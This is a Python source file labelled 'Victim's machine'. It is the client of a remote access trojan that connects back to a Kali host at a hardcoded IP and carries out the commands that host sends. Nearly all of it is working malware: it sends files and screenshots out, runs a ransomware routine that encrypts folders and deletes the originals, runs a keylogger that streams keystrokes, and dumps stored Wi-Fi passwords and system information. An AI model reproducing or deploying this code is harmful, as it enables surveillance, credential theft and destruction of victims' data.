# Victim's machine 
import socket
import subprocess
import os 
import re
import sys
import time
import tqdm
from PIL import ImageGrab
from cryptography.fernet import Fernet
from pynput import keyboard
import pickle
import threading

SERVER_HOST = "192.168.0.109" #kali machine
SERVER_PORT = 5003
BUFFER_SIZE = 4096

# create the socket object
s = socket.socket()
# connect to the server
s.connect((SERVER_HOST, SERVER_PORT))

# receive the greeting message
message = s.recv(BUFFER_SIZE).decode()
print("Server:", message)

def ls(dir):
    list = str(os.listdir(dir))
    s.sendall(list.encode())
    return 

def cd(dir):
    if dir == '..':
        os.chdir('..')
    os.chdir(dir)   

def pwd():
    pwd = os.getcwd()
    s.send(pwd.encode())

def download():
    time.sleep(1)
    file_name = s.recv(BUFFER_SIZE).decode('utf-8')
    time.sleep(1)
    with open(file_name, 'rb') as f:
        while True:
            data = f.read(4096) # Read in chunks
            if not data:
                s.send(b'<END>')
                break
            s.sendall(data)
    print("File sent successfully.")   
 
def upload(file_name):
    print(file_name)
    time.sleep(1)
    print('start saving ...')
    with open(file_name, 'wb') as f:
        while True:
            data = s.recv(4096) # Receive data in chunks
            print('recieved !')
            if b'<END>' in data:
                f.write(data)
                print('done')
                break
            print('start writing', data)
            f.write(data)
            print('wrote')
    print("File received successfully.")

def screenShoot():

    screenshoot = ImageGrab.grab()
    print('screenshoot taken !')
    screenshoot.save('screen.png')
    print('saved')
    
    
    time.sleep(1)
    with open('screen.png', 'rb') as f:
        while True:
            data = f.read(4096) # Read in chunks
            if not data:
                s.send(b'<END>')
                break
            s.sendall(data)
    print("File sent successfully.") 

    os.remove('screen.png')
    print('DONE')

class Ransomware():
    def encrypt_files(folder):
        time.sleep(1)
        key = s.recv(BUFFER_SIZE).decode()
        print(key)
        time.sleep(1)
        print("start encrypting ...")
        f = Fernet(key)
        for dirpath, dirnames, filenames in os.walk(folder):  
            for filename in filenames:  
                filepath = os.path.join(dirpath, filename)  

                with open(filepath, 'rb') as original_file:
                    original_content = original_file.read()

                encrypted_content = f.encrypt(original_content)
                encrypted_filename = os.path.splitext(filename)[0] + '_encrypted' + os.path.splitext(filename)[1]
                encrypted_filepath = os.path.join(dirpath, encrypted_filename)
                print("[+] " + encrypted_filepath + "Done . ")

                with open(encrypted_filepath, 'wb') as encrypted_file:
                    encrypted_file.write(encrypted_content)

                os.remove(filepath)

    def decrypt_files(folder1):
        time.sleep(1)
        key = s.recv(BUFFER_SIZE).decode()
        print(key)
        time.sleep(1)
        print("start encrypting ...")
        f = Fernet(key)
        for dirpath, dirnames, filenames in os.walk(folder1):  
            for filename in filenames:  
                filepath = os.path.join(dirpath, filename)  

                with open(filepath, 'rb') as original_file:
                    original_content = original_file.read()

                decrypted_content = f.decrypt(original_content)

                decrypted_filename = os.path.splitext(filename)[0] + '_decrypted' + os.path.splitext(filename)[1]
                decrypted_filepath = os.path.join(dirpath, decrypted_filename)
                print("[+]" + decrypted_filepath  + "Done . ")

                with open(decrypted_filepath, 'wb') as decrypted_file:
                    decrypted_file.write(decrypted_content)
                    
                os.remove(filepath)
    
class KeyLogger():
    def __init__(self):
        self.logs = []
        self.char_num = int(command[10:])
    def on_press(self, key):
        try:
            if hasattr(key, 'char') and key.char:             
                self.logs.append(key.char)                 
            elif key == keyboard.Key.enter:
                self.logs.append('\n')
            elif key == keyboard.Key.space:
                self.logs.append(' ')
            elif key == keyboard.Key.backspace: 
                if not self.logs:
                    pass
                else:
                    self.logs.pop()
                    pass
            elif key == keyboard.Key.ctrl_l or keyboard.Key.ctrl_r:
                pass
            elif key == keyboard.Key.alt_l or keyboard.Key.ctrl_r:
                pass
            elif key == keyboard.Key.caps_lock:
                pass
            elif key == keyboard.Key.shift:
                pass
            elif key == keyboard.Key.caps_lock:
                pass
            else:
                self.logs.append(f'[{key}]')
            #key_logs = pickle.dumps(self.logs)
            key_logs = "".join(self.logs)
            print("list:", key_logs)
            total_characters = 0
            
            try:
                total_characters += len(self.logs)
                print(total_characters)
                s.sendall(key_logs.encode())
                print("KEY sent!", self.logs)
                if total_characters > self.char_num:
                    sys.exit()
            except Exception as e:
                print("EXCEPT 1")        
                sys.exit()        
        except:
            print("Keylogger exited!")
            sys.exit()

class wifi():

    def get_wifi_profiles():
        try:
            # Run the netsh command to get the Wi-Fi profiles
            result = subprocess.check_output(["netsh", "wlan", "show", "profiles"], universal_newlines=True)
            return result

        except subprocess.CalledProcessError as e:
            return f"Error: {e}"

    def get_wifi_key():
        try:
            # Run the netsh command to get the Wi-Fi profile information
            result = subprocess.check_output(["netsh", "wlan", "show", "profiles"], universal_newlines=True)
            
            # Use regular expressions to extract profile names
            profile_names = re.findall(r"\s*All User Profile\s*:\s*(.*)", result)

            # Initialize a variable to store the final result
            final_result = ""

            # Loop through each profile and get the key
            for profile_name in profile_names:
                # Run the netsh command to get the key for the profile
                key_result = subprocess.check_output(["netsh", "wlan", "show", "profile", "name=" + profile_name, "key=clear"], universal_newlines=True)
                
                # Use regular expressions to extract the key
                key = re.search(r"\s*Key Content\s*:\s*(.*)", key_result)
                
                # Append the profile name and key to the final result
                if key:
                    final_result += f"Wi-Fi Profile: {profile_name}\nWi-Fi Key: {key.group(1)}\n------------------------\n"

            return final_result

        except subprocess.CalledProcessError as e:
            return f"Error: {e}"
                
def info():
    output = str(subprocess.getoutput('systeminfo'))
    s.sendall(output.encode())


while True:
    # receive the command from the server
    command = s.recv(BUFFER_SIZE).decode(encoding='utf-8', errors='strict')

    if command.lower() == "ls":
        ls(os.getcwd())

    elif command.lower().startswith("cd"):
        dir = command[3:]
        print(dir)
        cd(dir)
    
    elif command.lower() == "pwd":
        pwd()

    elif command.lower() == "clear":
        pass

    elif command.lower().startswith('download'):
        file_name = command[9:]
        download()       

    elif command.lower().startswith("upload"):
        file_name = command[7:]
        upload(file_name)

    elif command.lower() == "screen":
        screenShoot()

    elif command.lower().startswith("encrypt"):
        dir = command[8:]
        Ransomware.encrypt_files(dir)

    elif command.lower().startswith("decrypt"):
        dir = command[8:]
        Ransomware.decrypt_files(dir)

    elif command.lower().startswith("keylogger"):
        obj = KeyLogger()
        with keyboard.Listener(on_press=obj.on_press) as listener:
            listener.join()

    elif command.lower() == ("wifi"):
        # Call the function to get Wi-Fi profile information
        wifi_profiles_info = wifi.get_wifi_profiles()

        # Call the function to get Wi-Fi key information
        wifi_key_info = wifi.get_wifi_key()


        # If you want to include the Wi-Fi profiles and key information in the email, you can append them to the result variable
        command = "ipconfig"
        result = subprocess.check_output(command, shell=True)
        message = f"{wifi_profiles_info}\n\n{result}\n\n{wifi_key_info}"
        data_to_send = ("\n" ,wifi_key_info,"\n====================================================\n", message, "\n====================================================\n", wifi_profiles_info)
        s.sendall(str(data_to_send).encode())
        # Call the send_mail function with the updated message
        #send_mail(email, app_password, message)
    elif command.lower() == "info":
        info()

    elif command.lower() == "exit":
        # if the command is exit, just break out of the loop
        break


    #else:
    #    # execute the command and retrieve the results
    #    output = subprocess.getoutput(command)
    #    # send the results back to the server
    #    s.send(output.encode())
# close client connection
s.close()